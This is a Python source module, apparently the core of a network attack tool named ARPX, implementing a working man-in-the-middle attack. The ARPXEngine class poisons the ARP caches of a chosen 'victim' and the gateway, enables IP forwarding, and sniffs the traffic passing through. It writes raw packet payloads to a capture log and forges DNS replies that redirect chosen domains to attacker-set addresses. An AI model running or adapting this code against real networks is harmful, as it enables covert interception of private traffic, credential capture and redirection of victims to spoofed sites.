from .common import *  # noqa: F401,F403
from .net import default_iface, detect_gateway, list_interfaces, valid_ipv4
from .ui import c, log_dim, log_err, log_info, log_sec, log_warn, prompt
from .vendor import lookup_vendor




# ═══════════════════════════════════════════════════════════════
#  CORE ENGINE
# ═══════════════════════════════════════════════════════════════

class ARPXEngine:
    """Holds session state shared across all modules."""

    def __init__(self):
        self.target_ip: Optional[str] = None
        self.gateway_ip: Optional[str] = None
        self.iface: str = default_iface()
        self.target_mac: Optional[str] = None
        self.gateway_mac: Optional[str] = None
        self.my_ip: Optional[str] = None
        self.dns_rules: Dict[str, str] = {}
        self.log_path: str = os.path.expanduser("~/oarpx_capture.log")
        self._stop_event = threading.Event()
        self._pkt_queue: queue.Queue = queue.Queue(maxsize=2000)
        self._sent: int = 0
        self._lock = threading.Lock()
        self._log_file = None
        self._sniff_thread: Optional[threading.Thread] = None
        self._ip_forward_prev: Optional[str] = None
        self.last_scan: List[Dict[str, Any]] = []
        self._load_dns_rules()

    def _load_dns_rules(self):
        if os.path.exists(DNS_RULES_PATH):
            try:
                with open(DNS_RULES_PATH, "r", encoding="utf-8") as f:
                    data = json.load(f)
                if isinstance(data, dict):
                    self.dns_rules = {
                        str(k).lower(): str(v)
                        for k, v in data.items()
                        if valid_ipv4(str(v))
                    }
            except Exception:
                pass

    def save_dns_rules(self):
        try:
            with open(DNS_RULES_PATH, "w", encoding="utf-8") as f:
                json.dump(self.dns_rules, f, indent=2, sort_keys=True)
        except Exception as e:
            log_warn(f"Could not persist DNS rules: {e}")

    def enable_ip_forward(self) -> bool:
        path = "/proc/sys/net/ipv4/ip_forward"
        try:
            with open(path, "r") as f:
                self._ip_forward_prev = f.read().strip()
            if self._ip_forward_prev != "1":
                with open(path, "w") as f:
                    f.write("1\n")
                log_info("IP forwarding enabled for MiTM.")
            else:
                log_dim("IP forwarding already enabled.")
            return True
        except Exception as e:
            log_warn(f"Could not enable IP forwarding: {e}")
            return False

    def restore_ip_forward(self):
        if self._ip_forward_prev is None:
            return
        path = "/proc/sys/net/ipv4/ip_forward"
        try:
            with open(path, "w") as f:
                f.write(self._ip_forward_prev + "\n")
            log_info(f"IP forwarding restored to {self._ip_forward_prev}.")
        except Exception:
            pass
        self._ip_forward_prev = None

    def get_mac(self, ip: str) -> Optional[str]:
        if not SCAPY_OK:
            return None
        try:
            req = scapy.Ether(dst="ff:ff:ff:ff:ff:ff") / scapy.ARP(pdst=ip)
            ans, _ = scapy.srp(req, timeout=4, iface=self.iface, verbose=False)
            return ans[0][1].hwsrc if ans else None
        except Exception:
            return None

    def _spoof(self, target_ip: str, spoof_ip: str, target_mac: str):
        if not target_mac:
            return
        pkt = scapy.ARP(op=2, pdst=target_ip,
                        hwdst=target_mac, psrc=spoof_ip)
        scapy.send(pkt, iface=self.iface, verbose=False)

    def restore(self):
        if not all([self.target_ip, self.gateway_ip,
                    self.target_mac, self.gateway_mac]):
            return
        if not SCAPY_OK:
            return
        log_warn("Restoring ARP tables …")
        try:
            for _ in range(5):
                scapy.send(
                    scapy.ARP(op=2,
                              pdst=self.target_ip, hwdst=self.target_mac,
                              psrc=self.gateway_ip, hwsrc=self.gateway_mac),
                    iface=self.iface, verbose=False, count=1)
                scapy.send(
                    scapy.ARP(op=2,
                              pdst=self.gateway_ip, hwdst=self.gateway_mac,
                              psrc=self.target_ip, hwsrc=self.target_mac),
                    iface=self.iface, verbose=False, count=1)
                time.sleep(0.2)
            log_info("ARP tables restored.")
        except Exception as e:
            log_warn(f"ARP restore issue: {e}")

    def _dns_spoof(self, pkt):
        if not (pkt.haslayer(DNS) and pkt.haslayer(DNSQR)):
            return
        try:
            qname = pkt[DNSQR].qname.decode(errors="ignore").rstrip(".").lower()
        except Exception:
            return
        for rule_domain, fake_ip in list(self.dns_rules.items()):
            if rule_domain in qname:
                log_warn(f"DNS spoof  {c(YL, qname)}  →  {c(RD, fake_ip)}")
                try:
                    resp = (IP(dst=pkt[IP].src, src=pkt[IP].dst)
                            / UDP(dport=pkt[UDP].sport, sport=pkt[UDP].dport)
                            / DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                                  an=DNSRR(rrname=pkt[DNSQR].qname,
                                           ttl=300, rdata=fake_ip)))
                    scapy.send(resp, iface=self.iface, verbose=False)
                except Exception:
                    pass
                break

    def _sniffer_thread(self):
        def _enqueue(p):
            try:
                self._pkt_queue.put_nowait(p)
            except queue.Full:
                pass
        try:
            while not self._stop_event.is_set():
                scapy.sniff(
                    iface=self.iface,
                    prn=_enqueue,
                    store=False,
                    stop_filter=lambda _: self._stop_event.is_set(),
                    filter="udp port 53 or tcp or udp",
                    timeout=1,
                )
        except Exception:
            pass

    def _drain_queue(self, dns_enabled: bool, max_n: int = 50):
        for _ in range(max_n):
            try:
                pkt = self._pkt_queue.get_nowait()
            except queue.Empty:
                return
            if dns_enabled and pkt.haslayer(DNS):
                self._dns_spoof(pkt)
            if pkt.haslayer(scapy.Raw) and self._log_file:
                raw = pkt[scapy.Raw].load
                ts = time.strftime("%Y-%m-%d %H:%M:%S")
                try:
                    decoded = raw.decode("utf-8", errors="replace")
                except Exception:
                    decoded = repr(raw)
                if len(decoded) > 4096:
                    decoded = decoded[:4096] + "…[truncated]"
                try:
                    self._log_file.write(
                        f"[{ts}] {pkt.summary()}\n"
                        f"Payload: {decoded}\n\n")
                except Exception:
                    pass

    def run_spoof(self, dns_enabled: bool = False):
        self._stop_event.clear()
        self._sent = 0
        self.enable_ip_forward()
        try:
            self._log_file = open(self.log_path, "a", encoding="utf-8", buffering=1)
        except Exception as e:
            log_err(f"Cannot open log file: {e}")
            self._log_file = None
        self._sniff_thread = threading.Thread(target=self._sniffer_thread, daemon=True)
        self._sniff_thread.start()
        log_info(f"Spoofing  {c(CY, self.target_ip)}  ↔  {c(CY, self.gateway_ip)}")
        log_info(f"Log file  :  {c(DM, self.log_path)}")
        if dns_enabled:
            log_info(f"DNS rules :  {c(YL, str(len(self.dns_rules)))} active")
        log_warn("Press  Ctrl+C  to stop and restore ARP tables.")
        print(SEP)
        try:
            while not self._stop_event.is_set():
                self._spoof(self.target_ip, self.gateway_ip, self.target_mac)
                self._spoof(self.gateway_ip, self.target_ip, self.gateway_mac)
                with self._lock:
                    self._sent += 2
                sys.stdout.write(
                    f"\r  {YL}[>>]{R} ARP packets sent: "
                    f"{c(GR, str(self._sent))}"
                    f"  |  queue: {self._pkt_queue.qsize():<4}")
                sys.stdout.flush()
                self._drain_queue(dns_enabled)
                jitter = 1.2 + random.uniform(-0.3, 0.5)
                time.sleep(jitter)
        except KeyboardInterrupt:
            pass
        finally:
            self._stop_event.set()
            print()
            self.restore()
            self.restore_ip_forward()
            self._drain_queue(dns_enabled, max_n=200)
            if self._log_file:
                try:
                    self._log_file.close()
                except Exception:
                    pass
                self._log_file = None
            if self._sniff_thread and self._sniff_thread.is_alive():
                self._sniff_thread.join(timeout=2.5)
            self._sniff_thread = None




engine = ARPXEngine()




def _resolve_session(require_gateway: bool = True) -> bool:
    log_sec("SESSION CONFIGURATION")
    print(SEP)
    ifaces = list_interfaces()
    log_dim("Interfaces: " + ", ".join(ifaces[:12]))
    engine.iface = prompt("Interface", engine.iface or default_iface())
    engine.target_ip = prompt("Target IP  (victim)")
    if not engine.target_ip or not valid_ipv4(engine.target_ip):
        log_err("Valid target IPv4 is required.")
        return False
    if require_gateway:
        gw_guess = detect_gateway(engine.iface) or (engine.gateway_ip or "")
        engine.gateway_ip = prompt("Gateway IP", gw_guess)
        if not engine.gateway_ip or not valid_ipv4(engine.gateway_ip):
            log_err("Valid gateway IPv4 is required.")
            return False
        if engine.gateway_ip == engine.target_ip:
            log_err("Target and gateway must differ.")
            return False
    log_dim("Resolving MAC addresses …")
    engine.target_mac = engine.get_mac(engine.target_ip)
    if not engine.target_mac:
        log_err(f"Could not resolve MAC for  {engine.target_ip}")
        return False
    log_info(f"Target MAC   :  {c(CY, engine.target_mac)}  "
             f"({c(OR, lookup_vendor(engine.target_mac))})")
    if require_gateway:
        engine.gateway_mac = engine.get_mac(engine.gateway_ip)
        if not engine.gateway_mac:
            log_err(f"Could not resolve MAC for  {engine.gateway_ip}")
            return False
        log_info(f"Gateway MAC  :  {c(CY, engine.gateway_mac)}  "
                 f"({c(OR, lookup_vendor(engine.gateway_mac))})")
    try:
        engine.my_ip = scapy.get_if_addr(engine.iface)
    except Exception:
        engine.my_ip = "?"
    log_info(f"Attacker IP  :  {c(MG, engine.my_ip or '?')}")
    engine.log_path = prompt("Log file", engine.log_path)
    return True
